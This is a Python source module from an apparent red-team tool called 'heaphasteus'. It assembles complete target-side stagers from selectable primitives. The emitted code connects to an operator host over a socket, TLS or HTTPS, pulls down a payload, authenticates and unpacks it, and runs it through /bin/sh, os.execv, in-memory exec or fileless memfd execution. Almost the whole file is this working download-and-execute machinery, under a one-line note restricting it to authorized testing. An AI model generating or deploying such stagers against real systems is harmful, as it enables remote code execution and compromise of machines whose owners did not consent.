"""Recipe composer: language primitives -> generated code.

A recipe selects one primitive per stage:

    execution  - how the payload runs
    encryption - how bytes are protected
    transport  - how bytes arrive
    packaging  - how bytes are bundled

The Python renderer emits a complete target-side stager.  Other language packs
get a scaffold with the selected snippets until a dedicated renderer is added.
"""

from __future__ import annotations

from dataclasses import dataclass, field

from . import capabilities
from .capabilities import CATEGORIES, LanguagePack, Primitive
from .errors import BuildError


@dataclass
class Recipe:
    language: str = "python"
    execution: str | None = "subprocess"
    encryption: str | None = None
    transport: str | None = None
    packaging: str | None = None
    payload: str = "id"
    host: str = "127.0.0.1"
    port: int = 4444
    key: str = ""
    options: dict[str, str] = field(default_factory=dict)

    def selected(self) -> dict[str, str]:
        selected = {}
        for category in CATEGORIES:
            value = getattr(self, category)
            if value:
                selected[category] = value
        return selected


def _pack(recipe: Recipe) -> LanguagePack:
    try:
        pack = capabilities.get_pack(recipe.language)
    except KeyError as exc:
        raise BuildError(f"unknown language pack: {recipe.language}") from exc

    for category in CATEGORIES:
        key = getattr(recipe, category)
        if not key:
            continue
        try:
            primitive = pack.get(key)
        except KeyError as exc:
            raise BuildError(
                f"{recipe.language} has no {category} primitive {key!r}"
            ) from exc
        if primitive.category != category:
            raise BuildError(
                f"{key!r} is a {primitive.category} primitive, not {category}"
            )
    if not 1 <= recipe.port <= 65535:
        raise BuildError("port must be between 1 and 65535")
    return pack


def render(recipe: Recipe) -> str:
    """Render *recipe* to source code."""
    pack = _pack(recipe)
    if not recipe.selected():
        raise BuildError("select at least one primitive")
    if pack.renderer == "python":
        return _render_python(recipe, pack)
    return _render_generic(recipe, pack)


def _header(recipe: Recipe, pack: LanguagePack) -> list[str]:
    lines = [
        "#!/usr/bin/env python3" if pack.renderer == "python" else "",
        "# heaphasteus recipe",
        f"# language: {pack.language} ({pack.version})",
    ]
    for category in CATEGORIES:
        key = getattr(recipe, category)
        if key:
            primitive = pack.get(key)
            lines.append(f"# {category}: {primitive.key} - {primitive.name}")
    lines.append("# For authorized testing and lab use only.")
    lines.append("")
    return [line for line in lines if line != "" or True]


def _imports(recipe: Recipe) -> list[str]:
    imports: set[str] = set()
    if recipe.execution == "subprocess":
        imports.add("subprocess")
    elif recipe.execution in {"os-exec", "memfd"}:
        imports.add("os")
    if recipe.execution is None:
        imports.add("sys")

    if recipe.encryption in {"stream-hmac", "hmac"}:
        imports.update({"hashlib", "hmac"})
    elif recipe.encryption == "hashlib":
        imports.add("hashlib")
    elif recipe.encryption == "secrets":
        imports.add("secrets")
    elif recipe.encryption == "ssl":
        imports.add("ssl")

    if recipe.transport == "socket":
        imports.add("socket")
    elif recipe.transport == "ssl-socket":
        imports.update({"socket", "ssl"})
    elif recipe.transport == "http":
        imports.add("urllib.request")
    elif recipe.transport == "asyncio":
        imports.add("asyncio")
    elif recipe.transport is None:
        imports.add("sys")

    if recipe.packaging == "zip":
        imports.update({"io", "zipfile"})
    elif recipe.packaging == "tar":
        imports.update({"io", "tarfile"})
    elif recipe.packaging == "compress":
        imports.add("zlib")
    elif recipe.packaging == "serialize":
        imports.update({"base64", "json", "struct"})
    elif recipe.packaging == "zipimport":
        imports.add("zipimport")

    return [f"import {name}" for name in sorted(imports)]


def _transport_block(recipe: Recipe) -> list[str]:
    if recipe.transport is None:
        return [
            "def receive():",
            "    return sys.stdin.buffer.read()",
        ]
    if recipe.transport == "socket":
        return [
            "def receive():",
            "    chunks = []",
            "    with socket.create_connection((HOST, PORT)) as sock:",
            "        while True:",
            "            chunk = sock.recv(65536)",
            "            if not chunk:",
            "                break",
            "            chunks.append(chunk)",
            '    return b"".join(chunks)',
        ]
    if recipe.transport == "ssl-socket":
        return [
            "def receive():",
            "    ctx = ssl.create_default_context()",
            "    raw = socket.create_connection((HOST, PORT))",
            "    with ctx.wrap_socket(raw, server_hostname=HOST) as sock:",
            "        chunks = []",
            "        while True:",
            "            chunk = sock.recv(65536)",
            "            if not chunk:",
            "                break",
            "            chunks.append(chunk)",
            '    return b"".join(chunks)',
        ]
    if recipe.transport == "http":
        return [
            "def receive():",
            '    url = f"https://{HOST}:{PORT}/payload"',
            "    with urllib.request.urlopen(url) as response:",
            "        return response.read()",
        ]
    if recipe.transport == "asyncio":
        return [
            "async def _receive_async():",
            "    reader, writer = await asyncio.open_connection(HOST, PORT, ssl=True)",
            "    data = await reader.read()",
            "    writer.close()",
            "    await writer.wait_closed()",
            "    return data",
            "",
            "def receive():",
            "    return asyncio.run(_receive_async())",
        ]
    if recipe.transport == "smtp":
        return [
            "def receive():",
            '    raise NotImplementedError("implement IMAP/POP3 retrieval for the smtp transport")',
        ]
    raise BuildError(f"no Python transport renderer for {recipe.transport!r}")


def _encryption_block(recipe: Recipe) -> list[str]:
    if recipe.encryption is None:
        return ["def decrypt(blob):", "    return blob"]
    if recipe.encryption == "stream-hmac":
        key = recipe.key or "CHANGE_ME_32_BYTES____________"
        return [
            f'KEY = {key!r}.encode("utf-8")',
            "",
            "def _keystream(key, nonce, length):",
            "    out = bytearray()",
            "    counter = 0",
            "    while len(out) < length:",
            '        block = hmac.new(key, nonce + counter.to_bytes(8, "big"), hashlib.sha256).digest()',
            "        out.extend(block)",
            "        counter += 1",
            "    return bytes(out[:length])",
            "",
            "def decrypt(blob):",
            "    nonce, tag, ciphertext = blob[:16], blob[16:48], blob[48:]",
            "    expected = hmac.new(KEY, nonce + ciphertext, hashlib.sha256).digest()",
            "    if not hmac.compare_digest(tag, expected):",
            '        raise SystemExit("bad authentication tag")',
            "    stream = _keystream(KEY, nonce, len(ciphertext))",
            "    return bytes(a ^ b for a, b in zip(ciphertext, stream))",
        ]
    if recipe.encryption == "hmac":
        key = recipe.key or "CHANGE_ME_32_BYTES____________"
        return [
            f'KEY = {key!r}.encode("utf-8")',
            "",
            "def decrypt(blob):",
            "    tag, data = blob[:32], blob[32:]",
            "    expected = hmac.new(KEY, data, hashlib.sha256).digest()",
            "    if not hmac.compare_digest(tag, expected):",
            '        raise SystemExit("bad authentication tag")',
            "    return data",
        ]
    if recipe.encryption == "hashlib":
        return [
            "def decrypt(blob):",
            "    digest, data = blob[:32], blob[32:]",
            "    if hashlib.sha256(data).digest() != digest:",
            '        raise SystemExit("bad digest")',
            "    return data",
        ]
    if recipe.encryption == "secrets":
        return [
            "def decrypt(blob):",
            "    # secrets is used for key generation; no at-rest transform here",
            "    return blob",
        ]
    if recipe.encryption == "ssl":
        return [
            "def decrypt(blob):",
            "    # TLS is handled by the transport layer",
            "    return blob",
        ]
    raise BuildError(f"no Python encryption renderer for {recipe.encryption!r}")


def _packaging_block(recipe: Recipe) -> list[str]:
    if recipe.packaging is None:
        return ["def unpack(blob):", "    return blob"]
    if recipe.packaging == "zip":
        return [
            "def unpack(blob):",
            "    with zipfile.ZipFile(io.BytesIO(blob)) as archive:",
            '        return archive.read("payload")',
        ]
    if recipe.packaging == "tar":
        return [
            "def unpack(blob):",
            '    with tarfile.open(fileobj=io.BytesIO(blob), mode="r:gz") as archive:',
            '        member = archive.extractfile("payload")',
            "        if member is None:",
            '            raise SystemExit("payload not found in tar")',
            "        return member.read()",
        ]
    if recipe.packaging == "compress":
        return ["def unpack(blob):", "    return zlib.decompress(blob)"]
    if recipe.packaging == "serialize":
        return ["def unpack(blob):", "    return base64.b64decode(blob)"]
    if recipe.packaging == "zipimport":
        return [
            "def unpack(blob):",
            '    raise NotImplementedError("zipimport requires a filesystem archive")',
        ]
    raise BuildError(f"no Python packaging renderer for {recipe.packaging!r}")


def _execution_block(recipe: Recipe) -> list[str]:
    if recipe.execution is None:
        return ["def execute(data):", "    sys.stdout.buffer.write(data)"]
    if recipe.execution == "subprocess":
        return [
            "def execute(data):",
            '    subprocess.run(["/bin/sh", "-c", data.decode(errors="replace")], check=False)',
        ]
    if recipe.execution == "os-exec":
        return [
            "def execute(data):",
            '    os.execv("/bin/sh", ["/bin/sh", "-c", data.decode(errors="replace")])',
        ]
    if recipe.execution == "inmem":
        return [
            "def execute(data):",
            '    exec(compile(data.decode(), "<payload>", "exec"), {"__name__": "__main__"})',
        ]
    if recipe.execution == "memfd":
        return [
            "def execute(data):",
            '    fd = os.memfd_create("payload")',
            "    os.write(fd, data)",
            "    os.fchmod(fd, 0o700)",
            '    os.execv(f"/proc/self/fd/{fd}", [f"/proc/self/fd/{fd}"])',
        ]
    raise BuildError(f"no Python execution renderer for {recipe.execution!r}")


def _render_python(recipe: Recipe, pack: LanguagePack) -> str:
    lines = _header(recipe, pack)
    lines.extend(_imports(recipe))
    lines.extend(
        [
            "",
            f"HOST = {recipe.host!r}",
            f"PORT = {recipe.port}",
            f'PAYLOAD = {recipe.payload!r}.encode("utf-8")',
            "",
        ]
    )
    lines.extend(_transport_block(recipe))
    lines.append("")
    lines.extend(_encryption_block(recipe))
    lines.append("")
    lines.extend(_packaging_block(recipe))
    lines.append("")
    lines.extend(_execution_block(recipe))
    lines.extend(
        [
            "",
            'if __name__ == "__main__":',
            "    execute(unpack(decrypt(receive())))",
            "",
        ]
    )
    return "\n".join(lines)


def _render_generic(recipe: Recipe, pack: LanguagePack) -> str:
    lines = [
        f"# heaphasteus recipe: {pack.language}",
        f"# language pack: {pack.name} ({pack.version})",
        "# For authorized testing and lab use only.",
        "",
    ]
    for category in CATEGORIES:
        key = getattr(recipe, category)
        if not key:
            continue
        primitive = pack.get(key)
        lines.append(f"# --- {category}: {primitive.name} ---")
        if primitive.notes:
            lines.append(f"# note: {primitive.notes}")
        lines.append(primitive.snippet)
        lines.append("")
    return "\n".join(lines)


def summary(recipe: Recipe) -> str:
    stages = recipe.selected()
    if not stages:
        return f"{recipe.language}: <empty recipe>"
    parts = [f"{category}={key}" for category, key in stages.items()]
    return f"{recipe.language}: " + "  ".join(parts)
